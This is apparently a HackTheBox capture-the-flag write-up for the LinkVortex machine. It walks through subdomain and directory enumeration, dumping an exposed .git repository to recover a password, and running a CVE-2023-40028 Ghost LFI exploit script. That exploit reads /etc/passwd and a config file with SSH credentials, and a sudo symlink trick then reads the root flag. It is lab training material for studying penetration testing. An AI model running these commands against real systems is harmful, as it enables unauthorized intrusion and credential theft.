---
title: "LinkVortex HackTheBox Writeup: Git Leaks and Ghost File Disclosure"
description: >-
  LinkVortex HackTheBox Easy Linux machine writeup covering Subdomain
  Enumeration, Extracting Information from .git Directory (Git-Dumper),
  Information Leakage, LFI Exploitation (Ghost), with practical
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - linkvortex
  - subdomain-enumeration
  - information-leakage
  - lfi-exploitation-ghost
  - penetration-testing
  - privilege-escalation
---

# LinkVortex

{% embed url="https://app.hackthebox.com/machines/638" %}

{% hint style="warning" %}
**Skills:**

* Subdomain Enumeration
* Extracting Information from .git Directory (Git-Dumper)
* Information Leakage
* LFI Exploitation (Ghost)
* Abusing Sudo Privileges via Script (Double Symbolic Link)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2594).png" alt=""><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2595).png" alt=""><figcaption></figcaption></figure>

**Configuration of the /etc/hosts file**

We add the target's IP address to our `/etc/hosts` file to facilitate local DNS resolutions.

<figure><img src="../../../.gitbook/assets/image (2596).png" alt=""><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 linkvortex.htb -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2597).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard (22.80)

<figure><img src="../../../.gitbook/assets/image (2598).png" alt=""><figcaption></figcaption></figure>

### **Port 80**

<figure><img src="../../../.gitbook/assets/{E29B337D-5425-4FF6-BD1D-313C611421AD}.png" alt=""><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80 linkvortex.htb -oN targeted
```

<figure><img src="../../../.gitbook/assets/{22282BA5-7486-47EC-9FE7-8279FB952AF9}.png" alt=""><figcaption></figcaption></figure>

### **Directory Enumeration**

```bash
wfuzz -c -t 100 --hc=404,301 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt http://linkvortex.htb/FUZZ/
```

<figure><img src="../../../.gitbook/assets/image (2599).png" alt=""><figcaption></figcaption></figure>

### Panel Admin - Ghost

<figure><img src="../../../.gitbook/assets/{BF446D05-0595-411B-B871-916B470B3D1C}.png" alt=""><figcaption></figcaption></figure>

### **Discovery of a Sub-Domain**

We search for subdomains associated with `linkvortex.htb` using gobuster.

```bash
gobuster vhost -u http://linkvortex.htb --append-domain -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 100
```

We find the subdomain `dev.linkvortex.htb`. Here is the command to perform this search:

<figure><img src="../../../.gitbook/assets/image (2600).png" alt=""><figcaption></figcaption></figure>

Once the subdomain is found, we add it to the `/etc/hosts` file for easier access:

<figure><img src="../../../.gitbook/assets/image (2601).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{51979BBD-7EA9-4B2C-9BE8-B4F0C65F4E51}.png" alt=""><figcaption></figcaption></figure>

#### **Searching Directories in the New Subdomain**

We search existing directories on the `dev.linkvortex.htb` subdomain using `gobuster`:

```bash
gobuster dir -u http://dev.linkvortex.htb/ -w /usr/share/SecLists/Discovery/Web-Content/common.txt -t 100
```

We discover the `.git` directory, which could indicate an exposed Git repository.

<figure><img src="../../../.gitbook/assets/image (2602).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2603).png" alt=""><figcaption></figcaption></figure>

### **File Extraction with Git-Dumper**

We use the `git-dumper` tool to extract files from the `.git` directory and analyze them:

```git
git-dumper http://dev.linkvortex.htb/.git .git
```

<figure><img src="../../../.gitbook/assets/image (2604).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2605).png" alt=""><figcaption></figcaption></figure>

This allows us to obtain sensitive files, including a test file located in `ghost/core/test/regression/api/admin/authentication.test.js`, where we find a password:

<figure><img src="../../../.gitbook/assets/image (2606).png" alt=""><figcaption></figcaption></figure>

**Password found:**

```parser
OctopiFociPilfer45
```

<figure><img src="../../../.gitbook/assets/image (2607).png" alt=""><figcaption></figcaption></figure>

### **Login to the Ghost Admin Panel**

With this password, we try to connect to the Ghost administration panel using the `admin@linkvortex.htb` email address:

* **Email** : `admin@linkvortex.htb`
* **Password**: `OctopiFociPilfer45`

<figure><img src="../../../.gitbook/assets/image (2608).png" alt=""><figcaption></figcaption></figure>

## Vulnerability GHost - LFI

{% embed url="https://github.com/0xyassine/CVE-2023-40028" %}

<figure><img src="../../../.gitbook/assets/image (2609).png" alt=""><figcaption></figcaption></figure>

> During the port scan, we identified that the version of Ghost used (v5.58) is vulnerable to an LFI (Local File Inclusion) vulnerability, identified by CVE-2023-40028. To exploit this vulnerability, we download the exploit script and modify the target URL to point to our Ghost instance.

<figure><img src="../../../.gitbook/assets/image (2610).png" alt=""><figcaption></figcaption></figure>

Here is the command to run the exploit:

```bash
./LFI.sh -u admin@linkvortex.htb -p OctopiFociPilfer45
```

We then get a shell and can display files, like `/etc/passwd`.

<figure><img src="../../../.gitbook/assets/{4FD8233F-F945-4791-8BDA-22CBE8CD9D87}.png" alt=""><figcaption></figcaption></figure>

**Access to an Internal Route via LFI**

In the `.git` directory, we spotted a Docker file which provides us with an internal route to access a session: `/var/lib/ghost/config.production.json`.

<figure><img src="../../../.gitbook/assets/image (2611).png" alt=""><figcaption></figcaption></figure>

We use LFI to list files and find the credentials of a user named Bob:

<figure><img src="../../../.gitbook/assets/image (2612).png" alt=""><figcaption></figcaption></figure>

**Bob's credentials:**

* **User**: `bob@linkvortex.htb`
* **Password**: `fibber-talented-worth`

We connect to the target machine via SSH using Bob's credentials:

### Flag user.txt :)

We use the password `fibber-talented-worth` to log in and access the file `user.txt`, where we find the flag.

<figure><img src="../../../.gitbook/assets/image (2613).png" alt=""><figcaption></figcaption></figure>

## Flag root.txt :)

### SUDO - Clean/\_synLink.sh

We are looking for a vulnerability that allows for privilege escalation. We discover a file with SUID permissions.

<figure><img src="../../../.gitbook/assets/image (2615).png" alt=""><figcaption></figcaption></figure>

#### **Symlink Cleanup Script Analysis**

> We analyze a script named `clean_symlink.sh`, which checks if the file provided as an argument is a symlink pointing to a `.png` file. If the symlink points to a critical file, the script deletes it. Otherwise, it moves the symlink to the `/var/quarantined/` directory. If the `CHECK_CONTENT` environment variable is set to `true`, the script attempts to read the contents of the file.

Here is the command to create the symlinks necessary for exploitation:

```bash
ln -s /root/root.txt flag.txt
ln -s /home/bob/flag.txt flag.png
```

Then we run the script with the following command to get the root flag:

```bash
sudo CHECK_CONTENT=true /usr/bin/bash /opt/ghost/clean_symlink.sh /home/bob/flag.png 
```

We thus obtain the `root.txt` flag.

<figure><img src="../../../.gitbook/assets/image (2616).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{F6BA10D9-BB8B-4665-82C3-C660B5632C82}.png" alt="" width="524"><figcaption></figcaption></figure>
